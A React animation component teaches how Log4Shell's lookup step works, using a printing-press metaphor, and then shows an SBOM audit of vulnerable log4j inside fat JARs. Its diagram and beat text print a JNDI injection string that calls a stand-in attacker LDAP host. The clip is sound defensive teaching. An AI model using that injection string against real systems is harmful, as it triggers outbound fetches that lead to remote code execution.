'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'The cutaway copper press lifts open to expose its spinning lookup gears',
    story: 'Inside the mailroom printing press, the glass inspection hatch lifts open—revealing three toothed brass gears reading the envelope label instead of printing plain ink.',
    technical: 'APP-JVM-01 (PID 4418) passes X-Api-Version through logger.info() into log4j-core-2.14.1 MessagePatternConverter.',
  },
  {
    id: 1,
    tag: '02',
    title: 'Data crosses into action when formatMsgNoLookups defaults to false',
    story: 'Because the over-helpful brass gears treat the bracketed return note as a live dispatch order, passive text turns into an active command.',
    technical: 'Recursive StrSubstitutor resolves nested tokens and invokes JndiLookup.lookup() -> JndiManager -> InitialContext.',
  },
  {
    id: 2,
    tag: '03',
    title: 'Instead of closing the paper ledger, the press loads an outbound pneumatic canister',
    story: 'A glowing crimson vacuum canister rises out of the press manifold, primed to fire across the street for an external blueprint.',
    technical: 'InitialContext.lookup("ldap://198.51.100.42:1389/a") queues an outbound TCP/1389 directory request.',
  },
  {
    id: 3,
    tag: '04',
    title: 'SBOM auditors inspect nested side presses to expose hidden shaded fat JARs',
    story: 'Engineers sweep every hidden side mailbox in the building so no forgotten legacy gear set survives inside bundled archives.',
    technical: 'Automated SBOM & runtime classpath scans hunt shaded log4j-core < 2.17.1 inside fat JARs, WARs, and vendor appliances.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: 'PRESS GEARS', transform: 'scale(1.26) translate(68px, -18px)' },
  { id: 'DISPATCH', transform: 'scale(1.26) translate(-12px, -36px)' },
  { id: 'SBOM AUDIT', transform: 'scale(1.24) translate(-106px, -18px)' },
];

export function Log4jStep2LookupClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.l4s2-hatch'), { y: 0, opacity: 0.72 });
    tl.set(q('.l4s2-ledger'), { y: 12, opacity: 0.35 });
    tl.set(q('.l4s2-canister'), { y: 74, opacity: 0 });
    tl.set(q('.l4s2-sbom-panel'), { opacity: 0.28 });
    tl.set(q('.l4s2-sbom-beam'), { y: 0, opacity: 0 });
    tl.set(q('.l4s2-jar-flag'), { scale: 0.85, opacity: 0, transformOrigin: 'center center' });
    tl.set(q('.l4s2-bar'), { y: 14, opacity: 0.22 });

    // Beat 0: Cutaway glass hatch lifts up & brass gears start meshing
    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.l4s2-hatch'), { y: -62, opacity: 0.25, duration: clipPace.travel, ease: 'power2.out' }, 'b0');
    tl.to(q('.l4s2-gear-cw'), { rotation: 180, duration: clipPace.travel + 0.8, ease: 'none', transformOrigin: 'center center' }, 'b0');
    tl.to(q('.l4s2-gear-ccw'), { rotation: -240, duration: clipPace.travel + 0.8, ease: 'none', transformOrigin: 'center center' }, 'b0');
    tl.to(q('.l4s2-ledger'), { y: 0, opacity: 1, duration: clipPace.teach, ease: 'power2.out' }, 'b0+=0.2');
    tl.to({}, { duration: clipPace.hold });

    // Beat 1: Gears accelerate in crimson lookup overdrive
    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.l4s2-gear-cw'), { rotation: 480, duration: clipPace.travel + 0.6, ease: 'power1.inOut', transformOrigin: 'center center' }, 'b1');
    tl.to(q('.l4s2-gear-ccw'), { rotation: -620, duration: clipPace.travel + 0.6, ease: 'power1.inOut', transformOrigin: 'center center' }, 'b1');
    tl.to({}, { duration: clipPace.hold });

    // Beat 2: Crimson pneumatic dispatch canister rises into overhead street tube manifold
    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.l4s2-canister'), { y: 0, opacity: 1, duration: clipPace.travel, ease: 'back.out(1.4)' }, 'b2');
    tl.to({}, { duration: clipPace.hold });

    // Beat 3: Emerald SBOM audit scanner sweeps nested fat JARs / WARs
    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.l4s2-sbom-panel'), { opacity: 1, duration: 0.4, ease: 'power2.out' }, 'b3');
    tl.to(q('.l4s2-sbom-beam'), { opacity: 0.85, duration: 0.2 }, 'b3+=0.1');
    tl.to(q('.l4s2-sbom-beam'), { y: 175, duration: 1.0, ease: 'power1.inOut' }, 'b3+=0.2');
    tl.to(q('.l4s2-jar-flag'), { scale: 1, opacity: 1, stagger: 0.14, duration: clipPace.teach, ease: 'power2.out' }, 'b3+=0.35');
    tl.to(q('.l4s2-bar'), { y: 0, opacity: 1, duration: clipPace.teach, ease: 'power2.out' }, 'b3+=0.3');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-log4j-step2"
      stageLabel="STEP #2"
      mitreId="T1190"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="Cutaway copper mailroom printing press with three spinning brass MessagePatternConverter and JndiLookup gears loading a crimson pneumatic dispatch canister alongside an SBOM nested fat-JAR audit"
      >
        <defs>
          <linearGradient id="l4s2-bg" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#1d1820" />
            <stop offset="100%" stopColor="#0b101d" />
          </linearGradient>
          <linearGradient id="l4s2-copper" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#e89b64" />
            <stop offset="48%" stopColor="#b95a2a" />
            <stop offset="100%" stopColor="#6b2b11" />
          </linearGradient>
          <linearGradient id="l4s2-brass" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#fef08a" />
            <stop offset="50%" stopColor="#d97706" />
            <stop offset="100%" stopColor="#78350f" />
          </linearGradient>
          <linearGradient id="l4s2-crimson" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#fb7185" />
            <stop offset="50%" stopColor="#e11d48" />
            <stop offset="100%" stopColor="#881337" />
          </linearGradient>
          <linearGradient id="l4s2-glass" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#bae6fd" stopOpacity="0.34" />
            <stop offset="50%" stopColor="#38bdf8" stopOpacity="0.12" />
            <stop offset="100%" stopColor="#e0f2fe" stopOpacity="0.28" />
          </linearGradient>
        </defs>

        <FilmBackdrop prefix="l4s2" />

        {/* Architectural Workshop Frame */}
        <rect x="26" y="48" width="1148" height="436" rx="14" fill="url(#l4s2-bg)" stroke="#334155" strokeWidth="1.6" />
        <line x1="28" y1="428" x2="1172" y2="428" stroke="#b48a54" strokeWidth="2.4" strokeOpacity="0.45" />

        {/* Top Header */}
        <text x="28" y="30" fill="#e2e8f0" fontSize="12" fontWeight="700" fontFamily={FONT} letterSpacing="0.1em">
          LOG4SHELL · STEP #2 · CUTAWAY COPPER PRINTING PRESS &amp; NESTED SHADED JAR SBOM AUDIT
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#fda4af" fontSize="11.5" fontFamily={FONT}>
          log4j-core-2.14.1.jar · formatMsgNoLookups = false
        </text>

        {/* Left Incoming Parcel Paper Strip */}
        <g transform="translate(46, 178)">
          <rect x="0" y="0" width="184" height="194" rx="10" fill="#17141f" stroke="#f59e0b" strokeWidth="2" />
          <rect x="12" y="12" width="160" height="28" rx="5" fill="#451a03" stroke="#f59e0b" strokeWidth="1.2" />
          <text x="92" y="30" textAnchor="middle" fill="#fde68a" fontSize="10" fontWeight="700" fontFamily={FONT}>
            UNTRUSTED LABEL IN
          </text>
          <g className="l4s2-ledger">
            <rect x="14" y="52" width="156" height="84" rx="4" fill="#fffbeb" stroke="#d97706" strokeWidth="1.6" />
            <text x="24" y="72" fill="#92400e" fontSize="8.6" fontWeight="700" fontFamily={FONT}>
              logger.info(hdr)
            </text>
            <text x="24" y="92" fill="#b91c1c" fontSize="8.8" fontWeight="700" fontFamily={FONT}>
              {'${jndi:ldap://'}
            </text>
            <text x="24" y="108" fill="#b91c1c" fontSize="8.6" fontWeight="700" fontFamily={FONT}>
              198.51.100.42:1389
            </text>
            <text x="24" y="124" fill="#7c2d12" fontSize="8.6" fontWeight="700" fontFamily={FONT}>
              {'/a}'}
            </text>
          </g>
          <text x="92" y="160" textAnchor="middle" fill="#94a3b8" fontSize="9.2" fontFamily={FONT}>
            Expected: plain ink
          </text>
          <text x="92" y="178" textAnchor="middle" fill="#fda4af" fontSize="9.2" fontWeight="700" fontFamily={FONT}>
            Actual: live lookup
          </text>
        </g>

        {/* Feed Arrow into Copper Press */}
        <line x1="232" y1="274" x2="274" y2="274" stroke="#f59e0b" strokeWidth="4" strokeDasharray="8 5" />
        <polygon points="274,266 290,274 274,282" fill="#f59e0b" />

        {/* Center Hero: Cutaway Copper Mailroom Printing Press */}
        <g transform="translate(292, 92)">
          {/* Overhead Glass Pneumatic Manifold Exhaust Pipe */}
          <rect x="336" y="-42" width="70" height="72" rx="6" fill="url(#l4s2-glass)" stroke="#7dd3fc" strokeWidth="2" />
          <rect x="328" y="24" width="86" height="12" rx="3" fill="#475569" stroke="#cbd5e1" strokeWidth="1.4" />

          {/* Rising Crimson Pneumatic Dispatch Canister */}
          <g transform="translate(349, -30)">
            <g className="l4s2-canister">
              <rect x="0" y="0" width="44" height="58" rx="14" fill="url(#l4s2-crimson)" stroke="#fecdd3" strokeWidth="2" />
              <rect x="4" y="10" width="36" height="6" rx="2" fill="#fde68a" />
              <rect x="4" y="42" width="36" height="6" rx="2" fill="#fde68a" />
              <text x="22" y="33" textAnchor="middle" fill="#fff1f2" fontSize="8.4" fontWeight="700" fontFamily={FONT}>
                1389
              </text>
            </g>
          </g>

          {/* Heavy Copper Press Chassis */}
          <rect x="0" y="36" width="454" height="316" rx="16" fill="url(#l4s2-copper)" stroke="#fdba74" strokeWidth="2.8" />
          {/* Top Engraved Brass Nameplate */}
          <rect x="20" y="48" width="414" height="40" rx="6" fill="#281107" stroke="#f59e0b" strokeWidth="1.6" />
          <text x="227" y="66" textAnchor="middle" fill="#fde68a" fontSize="11.5" fontWeight="700" fontFamily={FONT}>
            COPPER MAILROOM PRESS · APP-JVM-01 (log4j-core-2.14.1)
          </text>
          <text x="227" y="82" textAnchor="middle" fill="#fda4af" fontSize="9.4" fontFamily={FONT}>
            MessagePatternConverter → StrSubstitutor → JndiLookup.lookup()
          </text>

          {/* Recessed Dark Mechanical Gear Chamber */}
          <rect x="24" y="100" width="406" height="202" rx="10" fill="#0b1120" stroke="#78350f" strokeWidth="2.4" />

          {/* Gear #1: MessagePatternConverter (Large Left Brass Gear) */}
          <g transform="translate(116, 202)">
            <g className="l4s2-gear-cw">
              <circle cx="0" cy="0" r="56" fill="none" stroke="url(#l4s2-brass)" strokeWidth="12" strokeDasharray="13 9" />
              <circle cx="0" cy="0" r="46" fill="#451a03" stroke="#fde68a" strokeWidth="2.4" />
              <line x1="-42" y1="0" x2="42" y2="0" stroke="#f59e0b" strokeWidth="5" />
              <line x1="0" y1="-42" x2="0" y2="42" stroke="#f59e0b" strokeWidth="5" />
              <circle cx="0" cy="0" r="14" fill="#fde68a" stroke="#78350f" strokeWidth="2" />
            </g>
          </g>
          <text x="116" y="276" textAnchor="middle" fill="#fde68a" fontSize="9.2" fontWeight="700" fontFamily={FONT}>
            MessagePatternConverter
          </text>

          {/* Gear #2: StrSubstitutor (Center Crimson-Rimmed Interlocking Gear) */}
          <g transform="translate(230, 170)">
            <g className="l4s2-gear-ccw">
              <circle cx="0" cy="0" r="46" fill="none" stroke="#fb7185" strokeWidth="11" strokeDasharray="11 8" />
              <circle cx="0" cy="0" r="37" fill="#4c0519" stroke="#fecdd3" strokeWidth="2.2" />
              <line x1="-32" y1="-18" x2="32" y2="18" stroke="#fb7185" strokeWidth="4.5" />
              <line x1="-32" y1="18" x2="32" y2="-18" stroke="#fb7185" strokeWidth="4.5" />
              <circle cx="0" cy="0" r="11" fill="#fecdd3" stroke="#881337" strokeWidth="2" />
            </g>
          </g>
          <text x="230" y="118" textAnchor="middle" fill="#fda4af" fontSize="9.2" fontWeight="700" fontFamily={FONT}>
            StrSubstitutor (Recursive)
          </text>

          {/* Gear #3: JndiLookup / JndiManager (Right Brass Gear Feeding Tube) */}
          <g transform="translate(340, 212)">
            <g className="l4s2-gear-cw">
              <circle cx="0" cy="0" r="50" fill="none" stroke="url(#l4s2-brass)" strokeWidth="12" strokeDasharray="12 8" />
              <circle cx="0" cy="0" r="41" fill="#3b0764" stroke="#f43f5e" strokeWidth="2.4" />
              <line x1="-36" y1="0" x2="36" y2="0" stroke="#fb7185" strokeWidth="4.5" />
              <line x1="0" y1="-36" x2="0" y2="36" stroke="#fb7185" strokeWidth="4.5" />
              <circle cx="0" cy="0" r="12" fill="#fda4af" stroke="#881337" strokeWidth="2" />
            </g>
          </g>
          <text x="340" y="282" textAnchor="middle" fill="#fda4af" fontSize="9.4" fontWeight="700" fontFamily={FONT}>
            JndiLookup → TCP/1389
          </text>

          {/* Lifted Glass Inspection Hatch */}
          <g transform="translate(24, 100)">
            <g className="l4s2-hatch">
              <rect x="0" y="0" width="406" height="198" rx="10" fill="url(#l4s2-glass)" stroke="#7dd3fc" strokeWidth="2" />
              <line x1="20" y1="22" x2="112" y2="114" stroke="#ffffff" strokeOpacity="0.26" strokeWidth="8" strokeLinecap="round" />
            </g>
          </g>

          {/* Bottom Press Paper Ledger Tray */}
          <rect x="44" y="314" width="366" height="26" rx="5" fill="#1e293b" stroke="#f59e0b" strokeWidth="1.4" />
          <text x="227" y="331" textAnchor="middle" fill="#fde68a" fontSize="9.6" fontWeight="700" fontFamily={FONT}>
            INITIALCONTEXT.LOOKUP() FIRED BEFORE LOG LINE WRITES TO DISK
          </text>
        </g>

        {/* Right Bay: Nested Shaded Fat JARs & SBOM Scanner */}
        <g transform="translate(778, 92)">
          <g className="l4s2-sbom-panel">
            <rect x="0" y="0" width="376" height="352" rx="14" fill="#0d1726" stroke="#10b981" strokeWidth="2.2" />
            <rect x="16" y="14" width="344" height="38" rx="6" fill="#064e3b" stroke="#34d399" strokeWidth="1.4" />
            <text x="188" y="31" textAnchor="middle" fill="#d1fae5" fontSize="11" fontWeight="700" fontFamily={FONT}>
              HIDDEN SIDE PRESSES · SBOM ARCHIVE AUDIT
            </text>
            <text x="188" y="46" textAnchor="middle" fill="#6ee7b7" fontSize="9.2" fontFamily={FONT}>
              Hunt nested log4j-core &lt; 2.17.1 inside fat JARs &amp; WARs
            </text>

            {/* Nested Shaded JAR Stack Visualization */}
            <g transform="translate(22, 70)">
              <rect x="0" y="0" width="332" height="68" rx="8" fill="#172033" stroke="#f59e0b" strokeWidth="1.8" />
              <rect x="12" y="12" width="44" height="44" rx="6" fill="#78350f" stroke="#fde68a" strokeWidth="1.4" />
              <text x="34" y="38" textAnchor="middle" fill="#fde68a" fontSize="9.5" fontWeight="700" fontFamily={FONT}>
                JAR
              </text>
              <text x="68" y="28" fill="#f8fafc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                billing-api-shaded.jar
              </text>
              <text x="68" y="48" fill="#fda4af" fontSize="9.4" fontFamily={FONT}>
                BOOT-INF/lib/log4j-core-2.14.1.jar
              </text>
              <g transform="translate(260, 18)">
                <g className="l4s2-jar-flag">
                  <rect x="0" y="0" width="60" height="28" rx="5" fill="#9f1239" stroke="#fecdd3" strokeWidth="1.2" />
                  <text x="30" y="18" textAnchor="middle" fill="#fff1f2" fontSize="9" fontWeight="700" fontFamily={FONT}>
                    VULN
                  </text>
                </g>
              </g>
            </g>

            <g transform="translate(22, 152)">
              <rect x="0" y="0" width="332" height="68" rx="8" fill="#172033" stroke="#f59e0b" strokeWidth="1.8" />
              <rect x="12" y="12" width="44" height="44" rx="6" fill="#78350f" stroke="#fde68a" strokeWidth="1.4" />
              <text x="34" y="38" textAnchor="middle" fill="#fde68a" fontSize="9.5" fontWeight="700" fontFamily={FONT}>
                WAR
              </text>
              <text x="68" y="28" fill="#f8fafc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                vendor-portal-appliance.war
              </text>
              <text x="68" y="48" fill="#fda4af" fontSize="9.4" fontFamily={FONT}>
                WEB-INF/lib/log4j-core-2.11.2.jar
              </text>
              <g transform="translate(260, 18)">
                <g className="l4s2-jar-flag">
                  <rect x="0" y="0" width="60" height="28" rx="5" fill="#9f1239" stroke="#fecdd3" strokeWidth="1.2" />
                  <text x="30" y="18" textAnchor="middle" fill="#fff1f2" fontSize="9" fontWeight="700" fontFamily={FONT}>
                    VULN
                  </text>
                </g>
              </g>
            </g>

            <g transform="translate(22, 234)">
              <rect x="0" y="0" width="332" height="68" rx="8" fill="#052e16" stroke="#22c55e" strokeWidth="1.8" />
              <rect x="12" y="12" width="44" height="44" rx="6" fill="#166534" stroke="#86efac" strokeWidth="1.4" />
              <text x="34" y="38" textAnchor="middle" fill="#dcfce7" fontSize="9.5" fontWeight="700" fontFamily={FONT}>
                JAR
              </text>
              <text x="68" y="28" fill="#f8fafc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                payments-worker-2026.jar
              </text>
              <text x="68" y="48" fill="#86efac" fontSize="9.4" fontFamily={FONT}>
                log4j-core-2.23.1.jar (Literal Only)
              </text>
              <g transform="translate(260, 18)">
                <g className="l4s2-jar-flag">
                  <rect x="0" y="0" width="60" height="28" rx="5" fill="#15803d" stroke="#bbf7d0" strokeWidth="1.2" />
                  <text x="30" y="18" textAnchor="middle" fill="#f0fdf4" fontSize="9" fontWeight="700" fontFamily={FONT}>
                    SAFE
                  </text>
                </g>
              </g>
            </g>

            {/* Emerald SBOM Sweep Laser */}
            <g transform="translate(18, 72)">
              <g className="l4s2-sbom-beam">
                <rect x="0" y="0" width="340" height="10" rx="5" fill="#34d399" fillOpacity="0.45" />
                <line x1="0" y1="5" x2="340" y2="5" stroke="#a7f3d0" strokeWidth="2.4" />
              </g>
            </g>

            <text x="188" y="330" textAnchor="middle" fill="#6ee7b7" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
              Scan runtime JVM classpaths + nested ZIP/JAR/WAR archives
            </text>
          </g>
        </g>

        {/* Bottom DFIR Summary Bar */}
        <g transform="translate(56, 504)">
          <g className="l4s2-bar">
            <rect x="0" y="0" width="1088" height="96" rx="12" fill="#230b14" stroke="#f43f5e" strokeWidth="2.2" />
            <rect x="18" y="18" width="186" height="60" rx="8" fill="#881337" stroke="#fda4af" strokeWidth="1.6" />
            <text x="111" y="44" textAnchor="middle" fill="#fff1f2" fontSize="12" fontWeight="700" fontFamily={FONT}>
              ROOT CAUSE
            </text>
            <text x="111" y="64" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              CVE-2021-44228
            </text>
            <text x="224" y="42" fill="#fff1f2" fontSize="13" fontWeight="700" fontFamily={FONT}>
              ARCHITECTURAL FLAW: Untrusted log text executes JndiLookup inside MessagePatternConverter
            </text>
            <text x="224" y="68" fill="#fde68a" fontSize="11.2" fontFamily={FONT}>
              CISA ED 22-02 requires full SBOM + shaded fat-JAR inspection across containers, VMs, and vendor appliances
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
